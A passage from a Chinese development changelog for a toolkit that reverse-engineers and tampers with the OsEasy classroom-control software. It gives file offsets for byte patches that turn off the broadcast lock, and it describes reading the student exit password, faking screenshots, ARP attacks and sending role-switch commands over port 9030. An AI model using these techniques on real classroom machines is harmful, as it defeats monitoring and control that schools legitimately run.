| 右：详情 | 该方案的键值 + MD5/大小 + 说明 | 该补丁的**每个写入点**：RVA、原字节 → 新字节、效果、注意事项 |
| 右：日志 | 有（保存/清空） | **有**（保存/清空） |

### 日志为什么两页都能看到

面板控件只能属于一个父容器，所以不能直接塞两份进去。做法是引入
`app/gui/common/widgets.py::LogFanout`：它把一次 `log()` 同时投给所有登记过的面板。
`PatchTab.log` 现在就是这个 fanout，文件页与内存页各挂一块 `LogPanel`；
任何子页（含备份/密码/假截图/广播窗口化）写日志，两页显示的内容始终一模一样，
点「清空」也会一起清。面板可以晚于 fanout 创建（`add()`），装配顺序不受限制。

### 顺带说明：「广播窗口化」是什么

它不是界面功能，而是**对 `MultiClient.exe` 的字节补丁**。教师端发起屏幕广播时，学生机默认会被
拉到 `NetTeachingDesktop` 全屏黑桌面、`ScreenRender.exe` 以 `fullscreen=1`（`WS_POPUP`）铺满、
同时锁键鼠；本页把那套行为改成普通窗口。三个方案：

| 方案 | 改的字节 | 效果 |
|---|---|---|
| B | `+0x34` 标记 1→2、`mode` 1→2、锁参数 1→0 | 走区域/窗口分支：成窗口 + 不锁键鼠 |
| C | B + `StartMulticast` 全屏分支守卫 `JNZ→JMP` | 多一道兜底 |
| E（默认） | 分发点 `pmgb` 块入口 `JMP` 到 `qygb` 块体 | 最小改动，全屏帧整体复用区域广播逻辑 |

输出写到 `MultiClient.patched.exe`，**不改原文件**；「仅校验(dry)」只核对锚点，「回滚校验」与原始样本比对。
它与内存 patch 的 ⑯/⑰/⑭ 是两套：那三个改运行中进程内存（重启失效），这页改磁盘文件（持久）。

![补丁 · 广播窗口化](docs/screenshot-patch-broadcast.png)

### 它和「文件 patch」里那几条是什么关系

同一份 `MultiClient.exe`（md5 `b8bb9b80…`、sha256 `c04f7634…`，1189376 字节）。把两边的补丁点换算到
同一个坐标（文件偏移）后，有四处是**同一个字节**：

| 文件偏移 | 本页 | 文件 patch 条目 | 内存 patch |
|---|---|---|---|
| `0x2C085` | 方案 E | `mc_broadcast_as_window` | — |
| `0x2BC86` | — | `mc_screen` | ⑬ |
| `0x193D7` | — | `sr_windowed` ▸ fullscreen 恒 0 | ⑯ |
| `0x1A210` | — | `sr_windowed` ▸ 不锁键鼠 / `mc_keyblock` | ⑭ |
| `0x0EF5A` | — | `sr_windowed` ▸ 不切黑桌面 / `mc_fullscreen_desktop` | ⑰ |
| `0x19835` | 方案 C 兜底点 | — | — |
| `0x2C2B7` / `0x2C35C` / `0x2C4C6` | 方案 B 三点 | — | — |

差别不在改什么，而在**谁管这次改动**：本页是离线另存一份（SHA256 白名单、硬编码绝对偏移、不进体检表、
不留 `.bak`、需使用者自行替换 `patched.exe`）；文件 patch 是就地原子改写（锚点定位、进体检表、有 
已修改/未修改 状态、可一键还原）。**方案 B 的三点与方案 C 的兜底点是本页独有的**，文件 patch 里没有对应条目。

落地建议：日常在学生机生效走文件 patch 的 `sr_windowed`（推荐位、可配子项）或 `mc_broadcast_as_window`；
本页留给「给别人的机器产出一份 patched.exe」这种离线场景。`mc_screen`（整帧丢弃）与任何窗口化方案互为
二选一，别同时勾。

### 验收

| 检查 | 结果 |
|---|---|
| `tests/gui_smoke.py` | OK（补丁页全部交互沿用原断言） |
| `tests/smoke.py` | ALL PASS |
| arch / undef / selftest | 152 模块 0 违规、0 问题、OK |
| 截图 | 新增 `docs/screenshot-patch-memory.png`（内存页含详情+日志） |

## 33. 维护约定（1.16.2：截图必须跟着界面走）

### 规矩

**改了任何界面控件，就要重拍 `docs/` 里的截图。** 这条现在不是口头约定，而是门禁：
`tests/smoke.py::test_screenshots_fresh` 会比对「界面源码 + 截图脚本」的内容指纹与
`docs/.shots.json` 里记录的值，不一致直接让 smoke 失败。

### 一条命令

```bash
python3 scripts/shots.py            # 重拍全部 20 张并更新清单
python3 scripts/shots.py -k patch   # 只重拍名字含 patch 的（调试用）
python3 scripts/shots.py --check    # 只检查，不重拍（CI / 提交前）
```

指纹覆盖 `oseasy_toolkit/app/gui/**/*.py` 与 `tools/dev/shot_*.py` 的**内容**——
不是 mtime，所以 `git checkout`、`cp -p` 这类操作不会误报；反过来，改一行界面代码就必然触发。

### 现有截图（23 张，顺序同 §4）

| 图 | 页面（层级） | 脚本 |
|---|---|---|
| `screenshot-teacher.png` | 9003 教师 | `shot_pages.py` |
| `screenshot-student.png` | 9003 学生 | `shot_student.py` |
| `screenshot-9030.png` | 9030 命令/Agent ▸ 9030 命令 | `shot_pages.py` |
| `screenshot-agent.png` | ▸ SYSTEM Agent ▸ 信息概览（默认页） | `shot_agent.py` |
| `screenshot-agent-files.png` | ▸ SYSTEM Agent ▸ 文件窗格 | `shot_agent.py` |
| `screenshot-agent-log.png` | ▸ SYSTEM Agent ▸ 命令终端 + 会话日志 | `shot_agent.py` |
| `screenshot-agent-multi.png` | ▸ SYSTEM Agent ▸ 多目标并存（1.28.0） | `shot_agent.py` |
| `screenshot-8045.png` | 8045 LissHelper | `shot_pages.py` |
| `screenshot-arp.png` | ARP 二层 | `shot_arp.py` |
| `screenshot-arp-both.png` | ARP 二层 ▸ 双向场景 | `shot_arp_both.py` |
| `screenshot-patch-memory.png` | 补丁 ▸ 内存 patch | `shot_memory.py` |
| `screenshot-patch.png` | 补丁 ▸ 文件 patch | `shot_patch.py` |
| `screenshot-patch-backup.png` | 补丁 ▸ 备份管理 | `shot_patch_backup.py` |
| `screenshot-oseasy-config.png` | OsEasy 配置 ▸ 配置（11 键 + 学生端密码） | `shot_oseasy_config.py` |
| `screenshot-oseasy-config-service.png` | OsEasy 配置 ▸ 服务（MMPC 服务 / 本机角色） | `shot_oseasy_config_service.py` |
| `screenshot-patch-fakescreen.png` | 补丁 ▸ 假截图 | `shot_patch_fakescreen.py` |
| `screenshot-patch-broadcast.png` | 补丁 ▸ 广播窗口化 | `shot_broadcast.py` |
| `screenshot-capture.png` | 抓包（listen 实抓） | `shot_capture.py` |
| `screenshot-advanced.png` | 高级 | `shot_advanced.py` |
| `screenshot-unlock.png` | 解锁 | `shot_unlock.py` |
| `screenshot-other.png` | 其他（座位号 → IP） | `shot_other.py` |
| `screenshot-scan.png` | 附：扫描对话框 | `shot_scan.py` |

截图统一在 `xvfb-run -a -s '-screen 0 1500x950x24'` 下生成，画幅一致；
`SHOT_OUT` / `SHOT_OUT_FILES` 可改输出路径。

### 验收

| 检查 | 结果 |
|---|---|
| `python3 scripts/shots.py --check` | 通过（20 张与界面一致） |
| `tests/smoke.py` | ALL PASS，新增「README 截图与界面对应(改了要重拍)」 |
| 反向验证 | 测试里伪造指纹后 `check()` 必须报「过期」，已覆盖 |

## 34. 本版特性（1.17.0：README 按页面顺序逐页配图）

### 问题

原来 §4「界面预览」只挑了 9 张图、说明散在各章：9003 学生、ARP 二层、备份管理、
core.conf 密码、假截图、Agent 会话日志这 6 个页面在 README 里根本没有图；
广播窗口化则只出现在 §32 的文字里。读者按页签顺序翻文档，一半页面看不到样子。

### 改法

§4 重写成「界面总览（按页签顺序，每页一图）」：外层页签从左到右，**页内嵌套的子页签
排在该页下面**并标「子页签」，每页都写了这一页做什么、关键控件在哪，后面接对应章节的
深入说明。覆盖关系：10 个外层页签 + 11 个内嵌子页签 = 21 个页面，用 18 张页面截图覆盖
（外层页由它的子页代表），OsEasy 配置有 2 张（配置 / 服务），加 1 张扫描对话框 = **20 张**。

新增 6 个截图脚本，全部走同一套 `scripts/shots.py`（指纹门禁照旧）：

| 新增脚本 | 图 |
|---|---|
| `tools/dev/shot_student.py` | 9003 学生 |
| `tools/dev/shot_arp.py` | ARP 二层 |
| `tools/dev/shot_patch_backup.py` | 补丁 ▸ 备份管理 |
| `tools/dev/shot_patch_password.py` | 补丁 ▸ core.conf 密码（§35 起改名为 `shot_oseasy_config.py`） |
| `tools/dev/shot_patch_fakescreen.py` | 补丁 ▸ 假截图 |
| `tools/dev/shot_agent.py`（扩第 3 张） | SYSTEM Agent ▸ 会话日志 |

两个让截图能说明问题的细节：备份页把样例目录拷到 `/tmp/oseasy-demo/os-easy` 并造 4 个 `.bak`
（否则表格是空的）；学生页固定写成 `10.13.0.200 / student / LAB-PC010 / 02:00:00:00:00:10`，
**不把构建机的真实 IP、主机名、MAC 带进文档**。

### 顺带修掉的两个真问题

**① core.conf 默认路径一直是错的。** 厂商安装包里配置在 `<安装目录>/skin/core.conf`，
而密码页原来按 `<安装目录>/core.conf` 拼，真机上那个文件不存在 —— 点「读取明文密码」必然失败，
还得自己手改路径。现在 `core/ospaths.py` 提供 `core_conf_candidates()` / `core_conf_path()`：
先找 `skin/core.conf`，再退到根目录那份，`tests/smoke.py::test_core_conf_path` 锁住这个顺序。

**② 四个工具子页没有日志格。** 备份管理 / core.conf 密码 / 假截图 / 广播窗口化 的操作结果
只写进 `PatchTab` 的 fanout，别的页签能看到，**自己这一页看不到** —— 点完按钮像没反应。
现在每页都有一块自己的 `LogPanel`（`app/gui/common/widgets.py::add_log_panel()`），
广播窗口化页下方那片空白也就填上了。

### 验收

| 检查 | 结果 |
|---|---|
| `python3 scripts/shots.py` | 20 张全部重拍，清单更新 |
| `python3 scripts/shots.py --check` | 通过（20 张与界面一致） |
| `tests/smoke.py` | ALL PASS（含新增 `test_core_conf_path`、截图新鲜度） |
| `tests/gui_smoke.py` | OK |
| arch / undef / selftest | 152 模块 0 违规、0 问题、OK |

### 未在本环境验证的部分

- 截图是 Linux clam 主题、xvfb 下 1500x950 抓的；Windows vista 主题下控件间距会有差别，
  页面结构一致，但没有在 Windows 上重拍。
- `core.conf` 在 `skin/` 下这一点取自样本目录（`samples/os-easy/skin/core.conf`）与
  `teacher_finder` 的既有注释，没有在真实 32 位安装环境里再核对一遍。

## 35. 本版特性（1.18.0：OsEasy 配置页 + 官方配置工具逆向）

### 先逆向，再写代码

厂商的官方配置工具是 `MultiMediaConfigForTradition.exe`（PE32，sha256 `d7dfd4d4…fa9cdfa3`）。
动手之前先把它挖清楚，报告写在主报告树：

- `reports/others/09_MULTIMEDIACONFIG_REVERSE.md`（490 行，已登记 `reports/README.md` 索引）
- `docs/analysis/os-easy-config-tool.md`（234 行，落地规格 + 键表 JSON）

关键结论：

| 结论 | 内容 |
|---|---|
| 改哪些键 | **11 个业务键**（`RemoteIp`/`channel`/`SearchType`/`IpProto`/`GeneralEducation`/`IpAddressFilter`/`Limit`/`ShowStuMainDlg`/`StuAutoStart`/`StuNavPos`/`StuNavShow`），其余 79 键原样透传 |
| 怎么写 | 点「保存」后**整体重写** `skin/core.conf`：`/k/v/` 每行一条、CRLF、**键按 ASCII 升序** |
| `/MD5/` | MD5(所有 key≠MD5 的 key+value 拼接) → 高半字节→低半字节查表 `NPQR6STU7VWX8YZ9`，**与本项目既有实现逐项一致** |
| `/Password/` | **它完全不碰**：无 Mash/DES/HMAC 进保存链，只当普通键透传 → 改配置不会让学生端密码失效 |
| 隐藏副作用 | 写 `TeaSide.ini` 的 `[TeaSide]Flag=0`（**已复刻**）；UDP `127.0.0.1:9030` 发 `{"type":"kill-student"}`、`WinExec` 静默装 KB3033929、按名强杀 16 个进程（**不复刻**） |

### 本版做了什么

**① 新增「OsEasy 配置」页签**（外层第 7 个，紧跟补丁）：安装目录 → 四组 11 键 → 退出密码 → 日志。（1.18.6 起拆成「配置 / 服务」两个子页、改名为「学生端密码」，见 §41。）
字段由 `features/oseasy_config/schema.py` 的键表驱动，控件由 `pages/oseasy_config/form.py` 生成 ——
键表就是逆向报告里那张表，改名/改范围只改一处。

**② 存储层**：`features/oseasy_config/conf.py` 的 `CoreConf` 是**按行**的键值模型 ——
保留未知键、行尾、编码；改一个键只替换那一行；`sort_keys()` 能逐字节复现官方写出的文件
（已用样本验证：排完与原文件**完全一致**）；写盘 `临时文件 + fsync + os.replace`，留 `.bak`，自动重签。

**③ 行为对齐，但不复刻危险副作用**：`features/oseasy_config/apply.py` 实现官方的门控与联动 ——
自动检测只写 `channel`、手动设置只写 `RemoteIp`、`ShowStuMainDlg=0` 时把 `StuAutoStart` 压成 0。
**不复刻**：静默装系统补丁、无条件杀进程、`Limit=1` 时顺带装管控组件。
「让改动生效（结束学生端进程）」做成需要确认的按钮。（1.18.4 起该按钮改名为「结束学生端进程」，
并补上「重启 MMPC 服务」——原设计对角色/`Limit` 无效，见 §39。）

**④ `TeaSide.ini` 也照官方写**：保存后把 `<安装目录>/TeaSide.ini` 写成 `[TeaSide] Flag=0`
（标记本机为学生端）。幂等、保留其它节，可用勾选框关掉。

**⑤ 退出密码搬家**：`补丁 ▸ core.conf 密码` → `OsEasy 配置 ▸ 退出密码`（1.18.6 起在「配置」子页内，改名「学生端密码」）。
理由：它改的是 `core.conf` 的一个字段（配置），不是程序字节；官方配置工具也证明配置与密码是两条链。
`app.patch.read_pw()/set_pw()/v_conf/v_stu` 保留为转发，外部脚本不受影响。

### 验收

| 检查 | 结果 |
|---|---|
| `test_osconfig_schema` | 11 键齐全；频道 1–30 / IPv4 四段 / `IpProto` 只认 0、6；门控与联动；**排序后与官方文件逐字节一致** |
| `test_osconfig_apply` | 改一个键只动它；其余键一个不丢；`/MD5/` 重算自洽；非法值不落盘；留 `.bak` |
| `test_osconfig_teaside` | 写出 19 字节 `[TeaSide]`+`Flag=0`、重复调用不重写、其它节保留 |
| `tests/gui_smoke.py` | 11 键都渲染出控件、读出样本值；改 `channel` → 保存 → 回读 `9`、`.bak` 存在 |
| `tests/smoke.py` | ALL PASS |
| arch / undef / selftest | 159 模块 0 违规、0 问题、OK |
| 截图 | 新增 `screenshot-oseasy-config.png`；密码那张已并入，总数仍 19 |

### 未在本环境验证的部分

- **「保存后学生端真的按新配置连」未在验证环境确认**：这里只有样本，没有能跑起来的学生端。
  已对齐的是「写出来的字节与官方一致」，运行期行为沿用既有 9003/7777 结论。
- 官方对**手动模式 IP 的校验细则**（是否要求同网段、是否 ping/ARP 探测）逆向未完全展开，
  本项目只覆盖了「IPv4 四段 0–255 / IPv6 ≤39 字符」这一层，比官方可能更宽松。
- `Limit=1` 的联动安装（`FUN_0041f6c0`）**故意不实现**，所以本工具设 `Limit=1` 不会自动装管控组件。

## 36. 本版修正（1.18.1：9030 命令面穷尽性复核 + 发送方上界面）

### 起因

看 `kill-student` 和 `start-teacher` 时冒出的三个疑问：9030 是不是只有 19 条？「教师端→学生端」
的反向命令到底有没有？每条命令是谁在什么情况下发的？旧报告 §4.3 自己就写着「诚实披露」，
还挂了 6 个「内联常量 VA 待补」和 8 条「发送方未定位」。

### 结论（`reports/mmpc/05_9030_COMMAND_COVERAGE.md`，344 行）

| 问题 | 结论 |
|---|---|
| 19 条是否穷尽 | **是**。19 级 `std::string::operator==` 链，19 个字面量各仅 1 个 xref，全部落在 `0x438b70–0x439dee` 且地址单调；链尾直接是函数收尾，**无第 20 条**、无整数/跳表分派、无第二个读 `type` 的函数 |
| 旧报告「6 个内联常量」 | **夸大**：`multi-config`/`uninstall`/`start-teacher`/`killallproc` 一直在字符串表里；只有 `vdi`(`0x46b79c`)、`quit`(`0x46b7dc`) 因长度低于 Ghidra 阈值未收表 |
| 8 条「发送方未定位」 | **全部闭合**，并翻出两个被误判的客户端：`MultiClient.exe`（`regedit-broadcast`、`idv-terminal-mac`）、`UnInstall.exe`（`uninstall`/`kill-deviceControl`/`kill-student`/`daemon`/`quit-daemon`） |
| 「教师端→学生端」 | **静态不存在**。MMPC 全二进制只有 `FUN_00435230` 读、`FUN_0043b930`（`start-teacher`）写，且只写 `L"1"`；19 条处理体无一条写 `Flag=0` |
| 谁写 `Flag=0` | 本机工具（`MultiMediaConfigForTradition`/`MultiMediaConfig`）与 `Student.exe` 的狗失败分支；**不经 9030** |
| 角色何时生效 | MMPC **只在服务启动时读一次** `Flag`（`FUN_00435230` 唯一调用者是 `ServiceMain`），所以只写 `0` 不重启不切换 |

一句话：**9030 是一个「只升不降」的角色开关面** —— 能被远程推到教师端，不能远程推回学生端。

### 本版改了什么

**① 命令目录补「发送方 + 触发条件」**：`domain/commands/mmpc9030.py` 新增 `SENDERS` 表并在
import 时并入 19 条命令（`senders` / `trigger` 两个键）。9030 页选中任一命令时，参数区下方直接显示
「发送方: … · 触发: …」，不用再翻报告。

**② 反向结论入库**：smoke 新增 `test_mmpc_command_senders` —— 19 条必须有发送方与触发条件、
`quit` 的发送方必须是 MMPC 自己、目录里不得出现 `Teacher.exe`/`MainLogic.dll`（它们不是 9030 客户端）、
且不得出现写 `Flag=0` 的命令。

**③ 报告树同步**：`reports/mmpc/05_9030_COMMAND_COVERAGE.md` + `reports/README.md` 索引；
旧报告 §3.3/§3.4/§4.2/§4.3/§10.4 顶部各加「⚠️ 见 05 报告勘误」（正文未改，勘误集中在新报告 §5 E1–E8）。

### 复核方式（独立验证的范围）

报告的命令字面量地址按 `0x400000` 基址给（PE 头声明的是 `0x68000`，两者差一个加载基址）。按
「VA − 0x400000 = RVA → 文件偏移」换算后逐个对字节：`0x46b79c`→`0x6ab9c`=`vdi\0`、
`0x46b7dc`→`0x6abdc`=`quit\0`、`0x46b770`→`0x6ab70`=`multi-config\0`、
`0x46b800`→`0x6ac00`=`killallproc\0`，**全部命中**。

### 验收

| 检查 | 结果 |
|---|---|
| `test_mmpc_command_senders` | 19 条均有发送方/触发；`quit`=MMPC 自连；无 Teacher/MainLogic；无写 `Flag=0` 的命令 |
| `tests/smoke.py` / `gui_smoke.py` | ALL PASS / OK（9030 页选中命令后参数区多一行发送方说明） |
| arch / undef / selftest | 159 模块 0 违规、0 问题、OK |

### 仍未闭合

- `MultiMediaConfig.exe` 第三处 `TeaSide` 写入（`0x41e5ca`，`Limit`/`RegisterType` 分支）**写什么值未定**，
  值来自一次调用返回；该二进制无反编译缓存、冷导入超时，需单独安排一次反编译。
- 各发送方的**精确 UI 事件名**只到「函数级 + 资源串线索」（如 `TurnOffTeacher`、`MainWnd.h_SafeExit`），
  要闭合得追 `FUN_00493a80`(51 KB)/`FUN_10076160`(110 KB)/`FUN_10083d20`(53 KB) 的消息绑定。
- `MultiClient.exe!0x42d9e0` 到底是裸 UDP 9030 还是 `ws://127.0.0.1:9030` 未定论（不影响 19 条结论）。

## 37. 本版修正（1.18.2：三项残余未知闭合 + 两处自纠）

### 三项全部闭合，其中两项推翻旧判断

| 项 | 旧判断 | 新结论 |
|---|---|---|
| `MultiMediaConfig.exe` 第三处 `TeaSide` 写入（`0x41e5ca`） | 写，值未定 | **是读**：IAT `0x4a7170` = `GetPrivateProfileIntW`（默认 `0`），`push "TeaSide"/"Flag"/0`；值存 `[ebp-0x94]`，在 `0x41e65c` 与 1 比较后**分流两套界面**（按「是否教师端」选 UI）。真正的写入只有 `0x43c654` 写 `"1"`、`0x43c692` 写 `"0"`，判据是局部字节（`0x43bc41` 置 0 / `0x43bfbb` 置 1），前置 `FUN_00417ef0() != 0` |
| 发送方 UI 事件名 | 只到函数级 | `multi-config` = 关窗口(X) →「安全退出」对话框 → 确认（控件 `MainWnd.h_SafeExit`，`res.config:368`）；`start-teacher` = **教师加密狗连接成功回调**（`FUN_004b1680` → `FUN_004a5950`）；`killallproc` = **学生端弹出菜单项**（`FUN_00493a80` 在 `FUN_0049d230` 的 `0x49ec03` 登记） |
| `MultiClient!0x42d9e0` 传输层 | WebSocket 客户端 | **裸 UDP**（判定 b）：函数体自证 `push "idv-terminal-mac"` → `push "type"` → `push 0x2346` → `push "127.0.0.1"`；可达集里 socket 层只有 `0x41b200`，调 `WSASocketW`/`bind`/`recvfrom`/`sendto`/`select`，**不可达** `connect`/`WSASend`/`WSARecv`/`listen`；全二进制无 `ws://` 字面量，`Sec-WebSocket-Key` 的唯一引用点仍在可达集外 |

因此「WebSocket 与 UDP 抢 9030」的 4 个假设**全部作废**——`MultiClient` 里那套 WS 实现属于另一条无关链路。19 条命令的结论未变。

### 复核过程中发现的两个真实缺陷

**① `pe.image_base()` 在 PE32 上算错 4 字节。** ImageBase 在 PE32 可选头 `+28`（PE32+ 才在 `+24`，因为 PE32 多一个 `BaseOfData`），旧实现一律按 `+24` 读，于是读到 `BaseOfData` 的值：样本上表现为 `0xA7000`/`0xEB000` 这类假基址，连带 `pe_va_to_offset()`（`loc_type="va"` 的补丁）对整个 PE32 全算错。已修，并加 `test_pe_image_base` 锁住：四个样本基址必须都是 `0x400000`、`VA 0x46B79C → 偏移 0x6AB9C = b"vdi\x00"`。

> 顺带说明：分析报告里的地址是按 `0x400000` 给的（Ghidra 加载基址），与 PE 头声明值不同是正常的；真正有误的是本项目的换算函数。

**② 截图指纹覆盖不全。** 9030/8045 页的「命令表 + 触发条件」是**渲染 `domain/commands/*.py` 的文字**，而指纹只哈希 `app/gui` —— 改了命令目录、截图没重拍也能过门禁。已把 `oseasy_toolkit/domain/commands` 加进 `scripts/shots.py` 的 `FINGERPRINT_DIRS`（本版就是靠它抓到截图过期的）。

### 同步改了什么

- `domain/commands/mmpc9030.py` 的 `SENDERS` 触发条件细化到函数/控件级（7 条改动）；9030 页详情里直接可见。
- 报告：`reports/mmpc/05_9030_COMMAND_COVERAGE.md` 新增 §7（344 → 512 行），§6 三项标「✅ 已闭合 → 见 7.x」，§5 勘误补 **E9/E10**（现 E1–E10）；`01_FULL_REVERSE.md` §3.4 勘误注扩为 E5/E6/E10；`reports/README.md` 行数与日期已更新。
- 规格：`docs/analysis/mmpc9030-command-matrix.md` 7 条 `trigger` 改可追证据，新增「命令 → UI 动作」表与 `ui_evidence` 字段（字段名不变、19 条齐全、JSON 自检通过）。

### 验收

| 检查 | 结果 |
|---|---|
| `test_pe_image_base` | 四个 PE32 样本基址均 `0x400000`；`VA 0x46B79C → 0x6AB9C` 命中 `vdi\0` |
| `test_mmpc_command_senders` | 19 条均有发送方/触发；`quit` = MMPC 自连；无 Teacher/MainLogic；无写 `Flag=0` 的命令 |
| smoke / gui_smoke | ALL PASS / OK |
| arch / undef / selftest | 159 模块 0 违规、0 问题、OK |
| 截图 | 19 张重拍（`domain/commands` 已进入指纹） |

### 仍未闭合

- `killallproc` 的具体**菜单项名称**：已定位到处理函数与登记点，但菜单项文本要解析 `StudentPopuoMenu-*.xml` 与 `res.config` 的绑定，未展开。
- `MultiMediaConfig.exe` 里 `Limit` 分支是否另有副作用：本版只确认了「读 Flag 选界面」与「两处写 0/1」，`Limit` 处理链未逐行读完。

## 38. 本版修正（1.18.3：四项残余未知清零，结论改为「零未决」）

### 收尾结果：又推翻两条

| 项 | 上一版判断 | 最终结论（REA 反编译） |
|---|---|---|
| `killallproc` 由哪个菜单项触发 | 学生端弹出菜单项 | **不是菜单项**。判定量是**主窗口动作码 `param_1 == 0x29`**，不是 `msg.sType` 也不是控件名：该分支先 `GetUserNameW` 拼 `cmd1`（`taskkill /F /FI "USERNAME eq <user>" /IM explorer.exe`），再在 `0x495405` 调 `FUN_004a3770` 发 `killallproc`，语义是「退出并清理」。**菜单面唯一会发 9030 的是「退出」** → `multi-config` |
| `Limit` 与角色切换 | 「无关」（未发现直接关系） | **有关**。`Limit` 业务键地址 `0x4a9ab0`，唯一引用 `0x43c845`，与两处 `Flag` 写入（`0x43c654`/`0x43c692`）**同在 `FUN_0043b910`**：只有「学生→教师」分支会启动 `Teacher.exe` 并在 `Limit != 0` 时再发 `{"type":"npd-auto"}` 拉起 DeviceControl；`Limit==0` 只是跳过这一步，`Teacher.exe` 照旧启动 |
| `MultiClient` 里的 WS 代码 | WebSocket 客户端（目标未知） | **只是一张 HTTP 头名注册表**。`Sec-WebSocket-Key` 唯一引用点在 `FUN_004705a0`，唯一调用者为 `0x4a32d0`（`call_once` 懒初始化）；全二进制无 `ws://`，没有业务侧 WS 连接 |

顺带纠正一个**方法性错误**：此前认为「`0x495405` 与菜单项比较链在同一函数内、只是地址更早」。REA 解析显示两者根本不在同一函数 —— `0x49a0fd`（`quit` 名比较）属 `FUN_0049a0c0`（2240 B），`0x495405` 属 `FUN_00493a80`（11582 B），且 `FUN_0049a0c0` 的 48 个被调者里没有 `0x493a80`。手工反汇编的地址邻近判断在这里并不可靠，REA 的函数边界一次就澄清了。

### 用 REA 复核的四处

| 断言 | 复核结果 |
|---|---|
| 两个触发点不在同一函数 | ✅ `0x49a0fd` → `FUN_0049a0c0`；`0x495405` → `FUN_00493a80` |
| `Limit` 引用与 `Flag` 写入同函数 | ✅ `0x43c845` 与 `0x43c654` 都落在 `FUN_0043b910` |
| `Sec-WebSocket-Key` 不是连接点 | ✅ xref 唯一 `0x47172b`，属 `FUN_004705a0`（6067 B），唯一调用者 `0x4a32d0` |
| 19 条 / TeaSide 单向 | 未变（前两版已复核，本版无新增反证） |

### 工具箱同步

- `domain/commands/mmpc9030.py`：`killallproc` 的触发改为「主窗口动作码 `0x29`（不是菜单项）」；`multi-config` 改为「菜单『退出』→ 退出密码框 → 『安全退出』对话框 → 确认」。9030 页选中命令即可看到这两条更正。
- 报告：`reports/mmpc/05_9030_COMMAND_COVERAGE.md` 新增 §8（512 → 713 行），§6 重写为「零未决」，勘误补 **E11/E12/E13**（现 E1–E13）；`reports/README.md` 行数/日期更新。
- 矩阵：`docs/analysis/mmpc9030-command-matrix.md` 的 `killallproc.trigger` 换成 REA 定论，新增 `menu_map`（13 项：控件名/中文/是否发 9030）与 `not_in_menu.killallproc`，19 条与字段名不变、JSON 自检通过。

### 「零未决」的准确含义

报告 §6 现在只剩**一条静态不可判定项**：`0x29` 这个动作码**由谁投递**（投递点位于 `std::function` 间接调用之后，静态追不到调用者）。已附可执行的动态实验：对 `0x4a3770` 下硬件执行断点，分别走「退出」与其余菜单项作对照，看命中与 `param_1 == 0x29`。
**它不影响任何主结论**：19 条是否穷尽、19 条发送方归属、TeaSide 单向（不能远程推回学生端）。

### 验收

| 检查 | 结果 |
|---|---|
| `test_mmpc_command_senders` | 19 条均有发送方/触发；无 Teacher/MainLogic；无写 `Flag=0` 的命令 |
| smoke / gui_smoke | ALL PASS / OK |
| arch / undef / selftest | 159 模块 0 违规、0 问题、OK |
| 截图 | 19 张重拍（9030 页两条触发条件文字已变） |

---

## 39. 本版修正（1.18.4：配置页的三处事实性错误）

起因是一个问题：「根据这几轮的挖掘，OsEasy 配置页面是否需要改？」查下去发现**页面上有三处说明是错的**，
而且错在关键处 —— 用户按它操作会改不动。三条都用 REA 重新反编译 `MultiMediaConfigForTradition.exe` 定案。

### 三处错在哪

| # | 页面原来写 | 实际情况 | 后果 |
|---|---|---|---|
| 1 | `IpAddressFilter`「官方仅在识别为学生端时写」 | 官方按**本机 IP 地址个数**门控：`GetAdaptersAddresses` → 容器 size → `==1` 不显示不写、`≥2` 才写、`0` 直接弹「无法获取到学生端IP」并退出。与教师端/学生端**无关** | 把「网卡数量」误讲成「角色」 |
| 2 | `Limit`「官方在置 1 时会顺带安装管控组件」 | `FUN_0041f6c0` 的参数是 **argv 标志**，不是 `Limit` 值。正常双击（无参数）→ 参数 0 → **什么都不装**；只有安装流程以参数 `0` 调用时才 `WinExec` 装 Npcap + `DriverInstall /d1=FbdATS /d2=easyusbflt /d3=ProcFireWall /d4=OeNetLimit`，且**从不卸载** | 把一个不存在的副作用当成「官方行为」 |
| 3 | 保存后写 `TeaSide.ini` 即算生效，另有「让改动生效（结束学生端进程）」 | `Flag` 只在 **MMPC 服务启动时读一次**；结束学生端进程既不读它，进程还会被 MMPC 守护重新拉起 | 用户以为改了角色，其实没变 |

顺带补上一条：官方保存链里是 `if (FUN_00416ee0() == 2) WinExec("Windows6.1-KB3033929-x64.msu")`，
而该函数返回的是 **`dwPlatformId`**（NT 系恒 2）—— 也就是**每次保存都会尝试**跑那个补丁包，不是「未装才跑」。

### 页面改了什么

| 改动 | 说明 |
|---|---|
| 工具条拆两行 | 第一行仍是「保存 / 写 TeaSide.ini」；第二行新增**本机角色**（读 `TeaSide.ini Flag`，1 = 教师端）与 **MMPC 服务**（`sc query` 状态） |
| 新按钮「重启 MMPC 服务」 | `sc stop MMPC` → 轮询等停止 → `sc start`；需管理员，拒绝访问时明确提示 |
| 「让改动生效」→「结束学生端进程」 | 确认框如实写两条限制：进程会被守护重拉、角色与 `Limit` 要重启服务；并指向正确做法 |
| 保存后追加提示 | 真写入 `TeaSide.ini` 时多打一行「角色标记只在 MMPC 服务启动时读取一次：点『重启 MMPC 服务』才生效」 |
| `ChannelSwith = 1` 黄字提示 | 复刻官方那句「频道在当前环境，设置将不生效」 |
| 三处字段说明重写 | 见上表；长解释不放字段旁（`ttk.Label` 的 `wraplength` 会撑开 grid 列宽、整页错位） |

### 新增代码

- `features/oseasy_config/service.py`（新）：`SERVICE = "MMPC"`、`parse_query()`（只认 `STATE` 行里的状态码，不认中英文）、`status()`、`wait_state()`、`restart()`。纯逻辑，非 Windows 返回说明而不抛异常。
- `features/oseasy_config/apply.py`：新增 `read_teaside()` —— 按 `GetPrivateProfileIntW` 语义解析（节/键大小写不敏感、非数字取 0、别的节里的 `Flag` 不算）。
- `app/gui/pages/oseasy_config/tab.py`：`_refresh_side()`、`_restart_service()`，`reload()` 顺带刷新角色/服务/频道提示。

### 验收

| 检查 | 结果 |
|---|---|
| `test_osconfig_teaside_read` | 缺失→0、`Flag=1`→1、大小写不敏感、非数字→0、其它节的 Flag 不算 |
| `test_mmpc_service_parse` | 英文/中文 `sc query` 输出都取到状态码；空输出与 `FAILED 1060` 返回 `None` |
| arch / undef / selftest | 160 模块 0 违规、0 问题、OK |
| smoke / gui_smoke | ALL PASS / OK |
| 截图 | 19 张重拍（配置页多了角色/服务一行与黄字提示） |

### 未在本环境验证的部分

1. **`sc` 的真实行为**（`query`/`stop`/`start` 的返回码、等待停止耗时）：开发机是 Linux，只验证了输出解析与「非 Windows 返回说明」；
2. **管理员权限失败路径**：`sc` 返回 5（拒绝访问）的分支只做了代码级处理，没在真机上触发过；
